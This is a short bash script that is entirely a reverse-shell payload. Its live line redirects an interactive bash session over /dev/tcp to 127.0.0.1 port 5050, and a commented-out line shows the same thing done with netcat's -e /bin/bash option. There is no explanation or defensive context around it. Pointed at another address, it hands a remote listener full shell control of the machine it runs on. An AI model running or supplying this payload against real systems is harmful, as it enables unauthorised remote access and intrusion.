#!/bin/bash
#port="5050"
#ip="127.0.0.1"

#nc -v "$ip" "$port" -e /bin/bash   
exec bash -i >& /dev/tcp/127.0.0.1/5050 0>&1   
